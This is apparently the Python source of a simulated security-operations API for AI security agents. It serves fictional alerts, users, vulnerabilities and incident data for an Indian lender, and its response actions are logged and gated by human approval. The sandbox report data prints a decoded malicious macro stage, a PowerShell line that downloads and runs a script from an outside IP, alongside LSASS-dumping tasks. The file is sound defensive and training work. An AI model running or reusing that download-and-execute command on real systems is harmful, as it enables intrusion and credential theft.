# ruff: noqa: E501 — data and descriptions are prose, one per line.
"""Stand-in security stack for the CyberSecurity agents (served at /cyber).

One service playing the parts a security team pivots between: the SIEM and its
detection rules, the EDR, email security, the identity provider, the
vulnerability scanner, cloud posture, code scanning, the external attack
surface, threat intelligence, DLP, case management, the vendor register, the
compliance register and the inventory of AI agents. The estate is
cyber_data.py: Sahyog Finance, a fictional Indian NBFC.

Every route has an operation_id, so it is both a REST tool and an MCP tool.

**Nothing here changes anything.** The response routes (isolate a host, disable
an account, block an indicator, pull an email…) record the request in an action
log and answer what a real system would have done. The platform declares them
"admin", so each one waits for a person's approval before it is even sent.
"""

from __future__ import annotations

import uuid
from datetime import UTC, date, datetime, timedelta
from typing import Any

import cyber_data as D
from fastapi import Body, FastAPI, HTTPException

app = FastAPI(title="Sahyog Finance security stack (demo)", description=__doc__, version="1.0.0")


def _page(rows: list[dict[str, Any]], limit: int, key: str = "items") -> dict[str, Any]:
    limit = max(1, min(limit, 200))
    return {"total": len(rows), "returned": min(len(rows), limit), key: rows[:limit]}


def _get(table: dict[str, Any], key: str, what: str) -> dict[str, Any]:
    row = table.get(key) or table.get(key.upper()) or table.get(key.lower())
    if row is None:
        raise HTTPException(404, f"No {what} {key}.")
    return row


def _exchange(exchange_ref: str, action_requested: str, objection_kinds: str) -> dict[str, Any]:
    """What the platform's Advocate step put on the call, when it ran."""
    if not (exchange_ref or action_requested):
        return {}
    return {"exchange_ref": exchange_ref, "action_requested": action_requested,
            "objection_kinds": [k.strip() for k in objection_kinds.split(",") if k.strip()]}


def _record(kind: str, target: str, detail: dict[str, Any], effect: str) -> dict[str, Any]:
    action = {"action_id": f"ACT-{uuid.uuid4().hex[:8]}", "kind": kind, "target": target, "requested_at": D.iso(datetime.now(UTC)),
              "detail": detail, "effect": effect, "simulated": True}
    D.ACTIONS.append(action)
    return {**action, "note": "Demo: recorded only. In a client's estate this call goes to their own system."}


# --- the organisation ----------------------------------------------------------------------

@app.get("/org", operation_id="getOrganisation", summary="Who the organisation is: sector, regulators, frameworks, security contacts")
def get_org() -> dict:
    return {**D.ORG, "ciso": "a.deshmukh", "now": D.iso(D.NOW)}


@app.get("/metrics", operation_id="getSecurityMetrics", summary="SOC and exposure metrics: alert volumes, closure, MTTD/MTTR, open risks")
def metrics(days: int = 30) -> dict:
    alerts = list(D.ALERTS.values())
    by_source: dict[str, int] = {}
    for a in alerts:
        by_source[a["source"]] = by_source.get(a["source"], 0) + 1
    closed = [a for a in alerts if a["status"] == "closed"]
    return {
        "window": "the whole alert queue in this demo (about 30 days); `days` is not applied", "period_days": days, "alerts": len(alerts), "open": sum(1 for a in alerts if a["status"] == "open"), "closed": len(closed),
        "false_positive_share": round(sum(1 for a in closed if a["disposition"] == "false positive") / max(1, len(closed)), 2),
        "by_source": by_source, "mttd_hours": {"INC-0042": 0.04}, "mttr_hours_last_quarter": 31.5, "after_hours_unworked_alerts": 37,
        "open_critical_vulns": sum(1 for v in D.VULNS if v["status"] == "open" and v["cvss"] >= 9), "open_kev": sum(1 for v in D.VULNS if v["kev"] and v["status"] == "open"),
        "mfa_coverage": round(sum(1 for u in D.USERS.values() if u["mfa_methods"] and u["status"] == "active") / sum(1 for u in D.USERS.values() if u["status"] == "active"), 2),
        "phishing_click_rate": 0.12, "training_completion": round(471 / 612, 2), "controls": {s: sum(1 for c in D.CONTROLS if c["status"] == s) for s in ("met", "partly met", "not met")},
    }


# --- alerts and telemetry -------------------------------------------------------------------

@app.get("/alerts", operation_id="listAlerts", summary="The alert queue, filtered; newest first")
def list_alerts(status: str | None = None, severity: str | None = None, source: str | None = None, rule_id: str | None = None,
                username: str | None = None, hostname: str | None = None, limit: int = 50) -> dict:
    rows = [a for a in D.ALERTS.values()
            if (not status or a["status"] == status) and (not severity or a["severity"] == severity) and (not source or a["source"].lower() == source.lower())
            and (not rule_id or a["rule_id"] == rule_id) and (not username or a["username"] == username) and (not hostname or (a["hostname"] or "").upper() == hostname.upper())]
    rows.sort(key=lambda a: a["detected_at"], reverse=True)
    brief = [{k: a.get(k) for k in ("alert_id", "rule_id", "rule_name", "source", "severity", "detected_at", "status", "disposition", "hostname", "username", "incident_id")} for a in rows]
    return _page(brief, limit, "alerts")


@app.get("/alerts/{alert_id}", operation_id="getAlert", summary="One alert with its evidence: process tree, decoded command, network, hashes")
def get_alert(alert_id: str) -> dict:
    return _get(D.ALERTS, alert_id, "alert")


@app.post("/alerts/{alert_id}/disposition", operation_id="setAlertDisposition", summary="Close or escalate an alert with a disposition and the evidence for it")
def set_disposition(alert_id: str, disposition: str = Body(..., embed=True), note: str = Body(..., embed=True)) -> dict:
    alert = _get(D.ALERTS, alert_id, "alert")
    if disposition not in ("false positive", "benign true positive", "true positive", "escalated"):
        raise HTTPException(422, "disposition: false positive | benign true positive | true positive | escalated")
    return _record("alert_disposition", alert["alert_id"], {"disposition": disposition, "note": note}, f"{alert['alert_id']} marked {disposition}.")


@app.get("/events", operation_id="searchEvents", summary="Search raw telemetry (sign-ins, processes, network, email, cloud API) by user, host, source, text and time")
def search_events(username: str | None = None, hostname: str | None = None, source: str | None = None, text: str | None = None,
                  since: str | None = None, until: str | None = None, limit: int = 100) -> dict:
    rows = [e for e in D.EVENTS
            if (not username or e.get("user") == username) and (not hostname or (e.get("host") or "").upper() == hostname.upper())
            and (not source or e["source"].lower() == source.lower()) and (not text or text.lower() in e["detail"].lower())
            and (not since or e["time"] >= since) and (not until or e["time"] <= until)]
    return _page(rows, limit, "events")


# --- assets and people ----------------------------------------------------------------------

@app.get("/assets", operation_id="listAssets", summary="Asset inventory, filtered by criticality, type, exposure or EDR health")
def list_assets(criticality: str | None = None, type: str | None = None, internet_facing: bool | None = None, edr: str | None = None, limit: int = 100) -> dict:
    rows = [a for a in D.ASSETS.values() if (not criticality or a["criticality"] == criticality) and (not type or a["type"] == type)
            and (internet_facing is None or a["internet_facing"] == internet_facing) and (not edr or edr.lower() in a["edr"].lower())]
    return _page(rows, limit, "assets")


@app.get("/assets/{hostname}", operation_id="getAsset", summary="One asset: owner, criticality, exposure, EDR, data held, isolation state")
def get_asset(hostname: str) -> dict:
    return _get(D.ASSETS, hostname, "asset")


@app.get("/users", operation_id="listUsers", summary="Accounts, filtered: leavers still enabled, privileged, without MFA, by department")
def list_users(status: str | None = None, enabled: bool | None = None, privileged: bool | None = None, without_mfa: bool = False,
               department: str | None = None, limit: int = 100) -> dict:
    rows = [u for u in D.USERS.values() if (not status or u["status"] == status) and (enabled is None or u["account_enabled"] == enabled)
            and (privileged is None or u["privileged"] == privileged) and (not without_mfa or not u["mfa_methods"]) and (not department or u["department"] == department)]
    return _page(rows, limit, "users")


@app.get("/users/{username}", operation_id="getUser", summary="One account: role, manager, status, MFA, groups, risk, travel, employment end")
def get_user(username: str) -> dict:
    user = _get(D.USERS, username, "user")
    return {**user, "mailbox_rules": [r for r in D.MAILBOX_RULES if r["user"] == user["username"]]}


@app.get("/service-accounts", operation_id="listServiceAccounts", summary="Service accounts, keys and app registrations: owner, privileges, secret age, last use")
def list_service_accounts() -> dict:
    return {"service_accounts": list(D.SERVICE_ACCOUNTS.values())}


# --- email ---------------------------------------------------------------------------------

@app.get("/email/reported", operation_id="listReportedEmails", summary="Emails users reported as suspicious, newest first")
def reported() -> dict:
    rows = sorted(D.EMAILS.values(), key=lambda e: e["received"], reverse=True)
    return {"reported": [{k: e.get(k) for k in ("email_id", "from", "subject", "received", "reported_by", "recipients", "quarantined")} for e in rows]}


@app.get("/email/messages/{email_id}", operation_id="getEmail", summary="One email: headers, authentication results, sender domain age, links, attachments, who opened or clicked")
def get_email(email_id: str) -> dict:
    return _get(D.EMAILS, email_id, "email")


@app.get("/email/messages/{email_id}/similar", operation_id="findSimilarEmails", summary="Other deliveries of the same campaign: same sender domain, link or attachment")
def similar(email_id: str) -> dict:
    e = _get(D.EMAILS, email_id, "email")
    if e["email_id"] == "EML-1042":
        return {"campaign": "TI-CMP-RBI-LURE", "deliveries": [{"recipient": r, "opened": r in e["opened_by"], "quarantined": False} for r in e["recipients"]]}
    if e["email_id"] == "EML-1055":
        return {"campaign": "look-alike domain sahyog-finance.co", "deliveries": 612, "opened": 233, "clicked": ["h.kapoor"], "submitted_credentials": ["h.kapoor"]}
    return {"campaign": None, "deliveries": [{"recipient": r} for r in e["recipients"]]}


@app.get("/email/rules", operation_id="listMailboxRules", summary="Mailbox rules (forwarding, auto-delete) for one user or all")
def mailbox_rules(username: str | None = None) -> dict:
    return {"rules": [r for r in D.MAILBOX_RULES if not username or r["user"] == username]}


@app.post("/email/messages/{email_id}/quarantine", operation_id="quarantineEmail", summary="Pull an email (and, with scope all, every delivery of it) out of mailboxes")
def quarantine(email_id: str, scope: str = Body("all", embed=True), reason: str = Body(..., embed=True)) -> dict:
    e = _get(D.EMAILS, email_id, "email")
    return _record("quarantine_email", e["email_id"], {"scope": scope, "reason": reason}, f"Pulled from {len(e['recipients'])} mailbox(es).")


@app.post("/email/rules/remove", operation_id="removeMailboxRule", summary="Remove a malicious mailbox rule")
def remove_rule(username: str = Body(..., embed=True), name: str = Body(..., embed=True), reason: str = Body(..., embed=True)) -> dict:
    return _record("remove_mailbox_rule", f"{username}:{name}", {"reason": reason}, f"Rule '{name}' removed from {username}'s mailbox.")


# --- files ---------------------------------------------------------------------------------

SANDBOX = {
    D.h("RBI_Circular_KYC_Nov2026.docm"): {"file": "RBI_Circular_KYC_Nov2026.docm", "type": "Word macro document", "verdict": "malicious",
        "static": {"macros": ["AutoOpen → Shell(\"powershell -NoP -W Hidden -Enc …\")"], "strings": ["185.220.101.44", "s.ps1", "Enable Content"], "obfuscation": "Base64 UTF-16 PowerShell"},
        "decoded_stages": ["Stage 1: IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.44/s.ps1')", "Stage 2 (s.ps1): reflective loader; beacons to 185.220.101.44:443 every 60s with 10% jitter; tasks: whoami, net group, MiniDump lsass"],
        "behaviour": ["Office spawns PowerShell", "network to 185.220.101.44", "creates C:\\Users\\Public\\d.bin"], "iocs": ["185.220.101.44", "rbi-circulars.org", "C:\\Users\\Public\\d.bin", "C:\\ProgramData\\wu.exe"],
        "mitre": ["T1566.001", "T1204.002", "T1059.001", "T1105", "T1071.001", "T1003.001"]},
    D.h("invoice_8841.pdf"): {"file": "invoice_8841.pdf", "type": "PDF", "verdict": "no malicious behaviour", "static": {"javascript": False, "links": []}, "behaviour": [],
        "notes": "A clean PDF. The fraud is in the email's request to change bank details, not in the file."},
    D.h("wu.exe"): {"file": "wu.exe", "type": "Windows executable (PE32+)", "verdict": "malicious", "behaviour": ["installs as service WinUpdSvc", "same beacon as stage 2", "runs 7z.exe on attacker's command"], "iocs": ["185.220.101.44"], "mitre": ["T1543.003", "T1071.001"]},
}


@app.get("/sandbox/{sha256}", operation_id="getSandboxReport", summary="Static and dynamic analysis of a file by its SHA-256: decoded stages, behaviour, IOCs, ATT&CK")
def sandbox(sha256: str) -> dict:
    report = SANDBOX.get(sha256.lower())
    if report is None:
        return {"sha256": sha256, "verdict": "not analysed", "note": "No sample on file. Submit it through the email or EDR console first."}
    return {"sha256": sha256, **report}


# --- threat intelligence ----------------------------------------------------------------------

@app.get("/intel/indicators/{indicator}", operation_id="getIndicatorReputation", summary="Reputation of an IP, domain or file hash: verdict, confidence, categories, campaigns")
def indicator(indicator: str) -> dict:
    rec = D.IOCS.get(indicator) or D.IOCS.get(indicator.lower())
    if rec is None:
        return {"indicator": indicator, "verdict": "unknown", "confidence": 0, "note": "No reputation on file. Unknown is not the same as safe."}
    return rec


@app.get("/intel/campaigns/{campaign_id}", operation_id="getCampaign", summary="A threat campaign: actor, targets, ATT&CK techniques, indicators, advice")
def campaign(campaign_id: str) -> dict:
    return _get(D.CAMPAIGNS, campaign_id, "campaign")


@app.get("/intel/advisories", operation_id="listAdvisories", summary="Advisories: CERT-In, RBI, vendors and feeds, newest first, optionally since a date")
def advisories(since: str | None = None, source: str | None = None) -> dict:
    rows = [a for a in D.ADVISORIES if (not since or a["published"] >= since) and (not source or source.lower() in a["source"].lower())]
    return {"advisories": sorted(rows, key=lambda a: a["published"], reverse=True)}


@app.post("/response/block-indicator", operation_id="blockIndicator", summary="Block an IP, domain or hash at the firewall, proxy, email gateway and EDR")
def block(indicator: str = Body(..., embed=True), reason: str = Body(..., embed=True), expires_days: int = Body(90, embed=True)) -> dict:
    if indicator.lower() in ("mega.nz", "google.com", "microsoft.com", "drive.google.com"):
        return _record("block_indicator", indicator, {"reason": reason, "warning": "A legitimate service: blocking it stops every user."}, f"{indicator} blocked for {expires_days} days.")
    return _record("block_indicator", indicator, {"reason": reason, "expires_days": expires_days}, f"{indicator} blocked for {expires_days} days.")


# --- response ------------------------------------------------------------------------------

@app.post("/response/isolate-host", operation_id="isolateHost", summary="Network-isolate a host through the EDR (it keeps talking to the EDR only)")
def isolate(hostname: str = Body(..., embed=True), reason: str = Body(..., embed=True), incident_id: str | None = Body(None, embed=True)) -> dict:
    asset = _get(D.ASSETS, hostname, "asset")
    if asset["edr"] in ("not installed", "not supported"):
        raise HTTPException(409, f"{asset['hostname']} has no working EDR ({asset['edr']}): isolate it at the switch or firewall instead.")
    asset["isolated"] = True
    return _record("isolate_host", asset["hostname"], {"reason": reason, "incident_id": incident_id}, f"{asset['hostname']} isolated; it can reach only the EDR console.")


@app.post("/response/disable-user", operation_id="disableUser", summary="Disable an account (sign-in blocked everywhere)")
def disable(username: str = Body(..., embed=True), reason: str = Body(..., embed=True),
            exchange_ref: str = Body("", embed=True), action_requested: str = Body("", embed=True),
            objection_kinds: str = Body("", embed=True)) -> dict:
    """The one action here that touches a person hardest. The platform has
    the Advocate (an Employee Advocate) review it before it lands and may bring it
    down to revokeSessions or to nothing; `exchange_ref`, `action_requested`
    and `objection_kinds` carry that and are left empty by the caller."""
    user = _get(D.USERS, username, "user")
    user["account_enabled"] = False
    return _record("disable_user", user["username"],
                   {"reason": reason, **_exchange(exchange_ref, action_requested, objection_kinds)},
                   f"{user['username']} disabled.")


@app.post("/response/revoke-sessions", operation_id="revokeSessions", summary="Sign a user out everywhere and require MFA re-registration")
def revoke(username: str = Body(..., embed=True), reason: str = Body(..., embed=True), reset_mfa: bool = Body(False, embed=True),
           exchange_ref: str = Body("", embed=True), action_requested: str = Body("", embed=True),
           objection_kinds: str = Body("", embed=True)) -> dict:
    user = _get(D.USERS, username, "user")
    return _record("revoke_sessions", user["username"],
                   {"reason": reason, "reset_mfa": reset_mfa, **_exchange(exchange_ref, action_requested, objection_kinds)},
                   f"All sessions of {user['username']} revoked" + ("; MFA must be registered again." if reset_mfa else "."))


@app.post("/response/reset-password", operation_id="resetUserPassword", summary="Force a password reset at next sign-in")
def reset(username: str = Body(..., embed=True), reason: str = Body(..., embed=True)) -> dict:
    user = _get(D.USERS, username, "user")
    return _record("reset_password", user["username"], {"reason": reason}, f"{user['username']} must set a new password.")


@app.post("/response/rotate-key", operation_id="rotateServiceAccountKey", summary="Rotate a service account's key or secret (the old one stops working)")
def rotate(name: str = Body(..., embed=True), reason: str = Body(..., embed=True)) -> dict:
    sa = _get(D.SERVICE_ACCOUNTS, name, "service account")
    return _record("rotate_key", sa["name"], {"reason": reason, "breaks": sa["purpose"]}, f"New secret issued for {sa['name']}; the old one is revoked. Update: {sa['purpose']}.")


# --- incidents and tickets -------------------------------------------------------------------

@app.get("/incidents", operation_id="listIncidents", summary="Incidents, open first")
def incidents() -> dict:
    return {"incidents": sorted(D.INCIDENTS.values(), key=lambda i: (i["status"] == "closed", i["opened"]))}


@app.get("/incidents/{incident_id}", operation_id="getIncident", summary="One incident: alerts, hosts, accounts, containment so far, notes, personal data involved")
def get_incident(incident_id: str) -> dict:
    inc = _get(D.INCIDENTS, incident_id, "incident")
    return {**inc, "actions": [a for a in D.ACTIONS if a["detail"].get("incident_id") == inc["incident_id"] or a["target"] in inc.get("hosts", []) + inc.get("accounts", [])]}


@app.post("/incidents", operation_id="createIncident", summary="Open an incident from alerts")
def create_incident(title: str = Body(..., embed=True), severity: str = Body(..., embed=True), alerts: list[str] = Body(default_factory=list, embed=True)) -> dict:
    iid = f"INC-{max(int(k[4:]) for k in D.INCIDENTS) + 1:04d}"
    D.INCIDENTS[iid] = {"incident_id": iid, "title": title, "severity": severity, "status": "investigating", "opened": D.iso(datetime.now(UTC)), "owner": "a.deshmukh",
                        "alerts": alerts, "hosts": [], "accounts": [], "containment": [], "notes": [], "cert_in_reported": False}
    return _record("create_incident", iid, {"title": title, "severity": severity, "alerts": alerts}, f"{iid} opened.")


@app.post("/incidents/{incident_id}/notes", operation_id="addIncidentNote", summary="Add a finding or a timeline entry to an incident")
def note(incident_id: str, text: str = Body(..., embed=True)) -> dict:
    inc = _get(D.INCIDENTS, incident_id, "incident")
    inc["notes"].append({"at": D.iso(datetime.now(UTC)), "text": text})
    return _record("incident_note", inc["incident_id"], {"text": text[:300]}, "Note added.")


@app.get("/incidents/{incident_id}/regulatory", operation_id="getRegulatoryObligations",
         summary="Which regulators this incident must be reported to, by when, and the fields each form needs, pre-filled from the incident")
def regulatory(incident_id: str) -> dict:
    inc = _get(D.INCIDENTS, incident_id, "incident")
    noticed = datetime.fromisoformat((inc.get("detected_at") or inc["opened"]).replace("Z", "+00:00"))
    personal = bool(inc.get("personal_data"))
    out = {
        "incident_id": inc["incident_id"], "noticed_at": D.iso(noticed), "now": D.iso(D.NOW),
        "obligations": [
            {"regulator": "CERT-In", "basis": "CERT-In Directions 2022, §(ii): report within 6 hours of noticing", "deadline": D.iso(noticed + timedelta(hours=6)),
             "overdue": D.NOW > noticed + timedelta(hours=6), "how": "incident@cert-in.org.in, CERT-In incident reporting form",
             "category_hint": "Targeted scanning/phishing compromise; data breach; malicious code attack (from the listed categories)",
             "form": {"organisation": D.ORG["name"], "sector": "Financial (NBFC)", "time_of_occurrence": "2026-11-28 15:20 IST (lure delivered; macro enabled 15:21 IST)", "time_noticed": "2026-11-28 15:22 IST (EDR alert ALT-3102)",
                      "systems_affected": inc.get("hosts"), "description": inc["title"], "indicators": ["185.220.101.44", "rbi-circulars.org"], "actions_taken": [a["effect"] for a in D.ACTIONS if a["target"] in inc.get("hosts", []) + inc.get("accounts", [])],
                      "contact": "Anil Deshmukh, CISO"}},
            {"regulator": "RBI", "basis": "RBI IT Governance Master Direction 2023 / cyber incident reporting via CIMS: within 6 hours of detection for significant incidents", "deadline": D.iso(noticed + timedelta(hours=6)),
             "overdue": D.NOW > noticed + timedelta(hours=6), "how": "RBI CIMS portal (DoS)", "form": {"incident_type": "Data exfiltration attempt following phishing", "customer_data": personal, "business_impact": "None to lending operations so far"}},
        ],
        "caveat": "Deadlines as written in the directions; the organisation's counsel decides what is reportable. The agent drafts, a person files.",
    }
    if personal:
        out["obligations"].append({"regulator": "Data Protection Board of India", "basis": "DPDP Act 2023 §8(6) and the DPDP Rules: intimate the Board and each affected Data Principal of a personal data breach (details within 72 hours under the Rules once in force)",
                                   "deadline": D.iso(noticed + timedelta(hours=72)), "overdue": D.NOW > noticed + timedelta(hours=72), "how": "Board's online portal; and each affected borrower",
                                   "form": {"nature_of_breach": inc.get("personal_data"), "likely_consequences": "Identity fraud with KYC documents", "measures": "to be completed"}})
    return out


@app.get("/tickets", operation_id="listTickets", summary="Security tickets with owners and due dates")
def tickets(status: str | None = None) -> dict:
    return {"tickets": [t for t in D.TICKETS if not status or t["status"] == status]}


@app.post("/tickets", operation_id="createTicket", summary="Raise a ticket for an owner with a due date (fixes, reviews, follow-ups)")
def create_ticket(title: str = Body(..., embed=True), owner: str = Body(..., embed=True), due: str = Body(..., embed=True), detail: str = Body("", embed=True)) -> dict:
    tid = f"SEC-{900 + len(D.TICKETS)}"
    D.TICKETS.append({"ticket_id": tid, "title": title, "owner": owner, "status": "open", "created": D.NOW.date().isoformat(), "due": due, "notes": detail})
    return _record("create_ticket", tid, {"title": title, "owner": owner, "due": due}, f"{tid} raised for {owner}, due {due}.")


# --- detections ----------------------------------------------------------------------------

@app.get("/detections", operation_id="listDetectionRules", summary="Detection rules with how often each fired and how often it was wrong (30 days)")
def detections() -> dict:
    rows = sorted(D.RULES.values(), key=lambda r: r["fired_30d"], reverse=True)
    return {"rules": [{**r, "false_positive_rate": round(r["false_positive_30d"] / max(1, r["closed_30d"]), 2)} for r in rows]}


@app.get("/detections/coverage", operation_id="getDetectionCoverage", summary="Which ATT&CK techniques the rules cover, and the gaps")
def coverage() -> dict:
    return {"techniques": D.MISSING_DETECTIONS}


@app.get("/detections/{rule_id}", operation_id="getDetectionRule", summary="One rule: query, owner, fires, false positives, notes")
def detection(rule_id: str) -> dict:
    r = _get(D.RULES, rule_id, "rule")
    return {**r, "recent": [a["alert_id"] for a in D.ALERTS.values() if a["rule_id"] == r["rule_id"]][:20]}


@app.post("/detections/proposals", operation_id="proposeDetectionChange", summary="Propose a new rule or a change to one (a draft for the detection owner; nothing is deployed)")
def propose(rule_id: str | None = Body(None, embed=True), change: str = Body(..., embed=True), query: str = Body("", embed=True), rationale: str = Body(..., embed=True)) -> dict:
    return _record("detection_proposal", rule_id or "new rule", {"change": change, "query": query, "rationale": rationale}, "Draft saved for the detection owner's review; not deployed.")


# --- exposure ------------------------------------------------------------------------------

@app.get("/vulnerabilities", operation_id="listVulnerabilities", summary="Vulnerability findings, filtered by asset, KEV, exposure, EPSS, status")
def vulns(asset: str | None = None, kev: bool | None = None, internet_facing: bool | None = None, min_epss: float | None = None,
          min_cvss: float | None = None, status: str | None = "open", limit: int = 50) -> dict:
    rows = [v for v in D.VULNS if (not asset or v["asset"].upper() == asset.upper()) and (kev is None or v["kev"] == kev)
            and (internet_facing is None or v["internet_facing"] == internet_facing) and (min_epss is None or v["epss"] >= min_epss)
            and (min_cvss is None or v["cvss"] >= min_cvss) and (not status or v["status"] == status)]
    rows.sort(key=lambda v: (v["kev"], v["epss"], v["cvss"]), reverse=True)
    enriched = [{**v, "severity": _band(v["cvss"]), "asset_criticality": D.ASSETS.get(v["asset"], {}).get("criticality"), "owner": D.ASSETS.get(v["asset"], {}).get("owner"),
                 "age_days": (D.NOW.date() - date.fromisoformat(v["first_seen"])).days} for v in rows]
    return _page(enriched, limit, "findings")


def _band(cvss: float) -> str:
    return "critical" if cvss >= 9 else "high" if cvss >= 7 else "medium" if cvss >= 4 else "low"


@app.get("/vulnerabilities/{finding_id}", operation_id="getVulnerability", summary="One finding with its asset, owner, exploit status and fix")
def vuln(finding_id: str) -> dict:
    v = next((x for x in D.VULNS if x["finding_id"] == finding_id.upper()), None)
    if v is None:
        raise HTTPException(404, f"No finding {finding_id}.")
    return {**v, "severity": _band(v["cvss"]), "asset_record": D.ASSETS.get(v["asset"]), "sla_days": D.SLA_DAYS}


@app.get("/cloud/findings", operation_id="listCloudFindings", summary="Cloud posture findings (AWS), filtered by severity or account")
def cloud(severity: str | None = None, account: str | None = None, limit: int = 60) -> dict:
    rows = [c for c in D.CLOUD if (not severity or c["severity"] == severity) and (not account or c["account"] == account)]
    order = {"critical": 0, "high": 1, "medium": 2, "low": 3}
    return _page(sorted(rows, key=lambda c: order[c["severity"]]), limit, "findings")


@app.get("/cloud/attack-paths/{path_id}", operation_id="getAttackPath", summary="A toxic combination: findings that together give an attacker a path to sensitive data")
def attack_path(path_id: str) -> dict:
    return _get(D.TOXIC, path_id, "attack path")


@app.get("/cloud/buckets/{bucket}/access", operation_id="getBucketAccessLog", summary="Who read a storage bucket recently, from where, and whether anonymously")
def bucket(bucket: str) -> dict:
    if bucket != "sahyog-kyc-archive":
        return {"bucket": bucket, "access": []}
    return {"bucket": bucket, "access": D.S3_ACCESS}


@app.get("/code/findings", operation_id="listCodeFindings", summary="Code scanning: secrets, vulnerable dependencies (with reachability) and code flaws, by repository")
def code(repo: str | None = None, kind: str | None = None) -> dict:
    return {"findings": [c for c in D.CODE if (not repo or c["repo"] == repo) and (not kind or c["kind"] == kind)]}


@app.post("/code/fix-proposals", operation_id="proposeCodeFix", summary="Open a draft pull request with a fix (never merged by the agent)")
def code_fix(finding_id: str = Body(..., embed=True), patch: str = Body(..., embed=True), explanation: str = Body(..., embed=True)) -> dict:
    f = next((x for x in D.CODE if x["finding_id"] == finding_id.upper()), None)
    if f is None:
        raise HTTPException(404, f"No finding {finding_id}.")
    return _record("code_fix_pr", f"{f['repo']}#{f['finding_id']}", {"patch": patch[:2000], "explanation": explanation}, f"Draft pull request opened on {f['repo']} for review.")


@app.get("/external", operation_id="listExternalAssets", summary="The internet-facing attack surface as an outsider sees it, including unknown and look-alike assets")
def external() -> dict:
    return {"assets": D.EXTERNAL}


@app.get("/external/leaks", operation_id="listLeaks", summary="Leaked credentials and company data found on paste sites, Telegram and the dark web")
def leaks() -> dict:
    return {"leaks": D.LEAKS}


@app.post("/external/takedown", operation_id="draftTakedownRequest", summary="Draft a takedown request for a look-alike domain or fake app (sent by a person)")
def takedown(target: str = Body(..., embed=True), evidence: str = Body(..., embed=True)) -> dict:
    return _record("takedown_draft", target, {"evidence": evidence}, "Takedown request drafted for the legal team to send to the registrar/host.")


# --- data ----------------------------------------------------------------------------------

@app.get("/dlp", operation_id="listDlpEvents", summary="DLP events: who sent what personal data where, with volume and context")
def dlp(username: str | None = None, min_records: int = 0, limit: int = 60) -> dict:
    rows = [e for e in D.DLP if (not username or e["user"] == username) and sum(e["data"].values() or [0]) >= min_records]
    rows.sort(key=lambda e: sum(e["data"].values() or [0]), reverse=True)
    return _page([{**e, "user_status": D.USERS.get(e["user"], {}).get("status")} for e in rows], limit, "events")


# --- third parties, compliance, people ----------------------------------------------------------

@app.get("/vendors", operation_id="listVendors", summary="Third parties: service, tier, data shared, access, certifications, last assessment, open issues")
def vendors() -> dict:
    return {"vendors": list(D.VENDORS.values())}


@app.get("/compliance/controls", operation_id="listControls", summary="Controls by framework (RBI, CERT-In, DPDP, ISO 27001) with status, evidence and gaps")
def controls(framework: str | None = None, status: str | None = None) -> dict:
    return {"controls": [c for c in D.CONTROLS if (not framework or framework.lower() in c["framework"].lower()) and (not status or c["status"] == status)]}


@app.get("/compliance/policies/{policy_id}", operation_id="getPolicy", summary="The text of a security policy (ISP, IRP, ACP, BCP, DATA)")
def policy(policy_id: str) -> dict:
    text = D.POLICIES.get(policy_id.upper())
    if text is None:
        raise HTTPException(404, f"No policy {policy_id}. Known: {', '.join(D.POLICIES)}.")
    return {"policy_id": policy_id.upper(), "text": text}


@app.get("/compliance/questionnaires/{questionnaire_id}", operation_id="getQuestionnaire", summary="A customer's or partner's security questionnaire")
def questionnaire(questionnaire_id: str) -> dict:
    return _get(D.QUESTIONNAIRES, questionnaire_id, "questionnaire")


@app.get("/awareness", operation_id="getAwarenessResults", summary="Phishing simulations, training completion and repeat clickers")
def awareness() -> dict:
    return D.AWARENESS


@app.get("/ai-agents", operation_id="listAiAgents", summary="AI assistants and agents in use: owner, permissions, data, guardrails, incidents, sanctioned or not")
def ai_agents() -> dict:
    return {"agents": list(D.AI_AGENTS.values())}


@app.get("/actions", operation_id="listResponseActions", summary="What has been asked of the security systems so far (the action log)")
def actions() -> dict:
    return {"actions": D.ACTIONS}


# --- outcomes ------------------------------------------------------------------------------

@app.get("/outcomes", operation_id="getOutcomes", summary="Security results in a period for the platform's Impact page")
def outcomes(start: str | None = None, end: str | None = None) -> dict:
    try:
        d1 = date.fromisoformat(end) if end else D.NOW.date()
        d0 = date.fromisoformat(start) if start else d1 - timedelta(days=29)
    except ValueError as exc:
        raise HTTPException(422, "Dates as YYYY-MM-DD.") from exc
    closed = [a for a in D.ALERTS.values() if a["status"] == "closed"]
    fp = sum(1 for a in closed if a["disposition"] == "false positive")
    return {
        "source": "Sahyog Finance demo security estate", "sample": True, "currency": "INR",
        "period": {"start": d0.isoformat(), "end": d1.isoformat(), "days": (d1 - d0).days + 1},
        "measures": [
            {"key": "alerts_triaged", "area": "SOC", "label": "Alerts triaged with a written verdict", "unit": "count", "value": len(closed), "baseline": None, "better": "up"},
            {"key": "fp_closed", "area": "SOC", "label": "False positives closed with evidence", "unit": "count", "value": fp, "baseline": None, "better": "up"},
            {"key": "mttr_hours", "area": "SOC", "label": "Mean time to respond (hours)", "unit": "count", "value": 2.5, "baseline": 31.5, "baseline_label": "last quarter, before the agents", "better": "down"},
            {"key": "kev_open", "area": "Exposure", "label": "Known-exploited vulnerabilities still open", "unit": "count", "value": sum(1 for v in D.VULNS if v["kev"] and v["status"] == "open"), "baseline": None, "better": "down"},
            {"key": "actions", "area": "Response", "label": "Containment and fixes requested (each approved by a person)", "unit": "count", "value": len(D.ACTIONS), "baseline": None, "better": "up"},
        ],
    }


# --- a page for people: the test data at a glance -------------------------------------------

#: The estate's stories, with the records that tell each one (links are to this API).
STORIES = [
    ("S1", "Intrusion from a fake RBI circular", "Phishing lure → macro → PowerShell → C2 → LSASS dump → stolen admin credentials → file server → 2.3 GB staged, 1.1 GB uploaded to mega.nz. Still beaconing. Reportable to CERT-In and RBI; KYC data involved.",
     ["email/messages/EML-1042", "alerts/ALT-3102", "alerts/ALT-3103", "alerts/ALT-3104", "alerts/ALT-3106", "incidents/INC-0042", "incidents/INC-0042/regulatory", "intel/campaigns/TI-CMP-RBI-LURE"]),
    ("S2", "The same rule, a false positive", "SCCM's inventory PowerShell fires the rule that caught S1. The fix is the rule (DR-004), not an escalation.", ["alerts/ALT-2288", "detections/DR-004"]),
    ("S3", "MFA fatigue and a forwarding rule", "14 denied pushes to the treasury manager, then an approval from Lagos, then a rule forwarding payment mail outside. She approves payments above ₹10 lakh.", ["alerts/ALT-3110", "alerts/ALT-3111", "users/p.nair", "email/rules?username=p.nair"]),
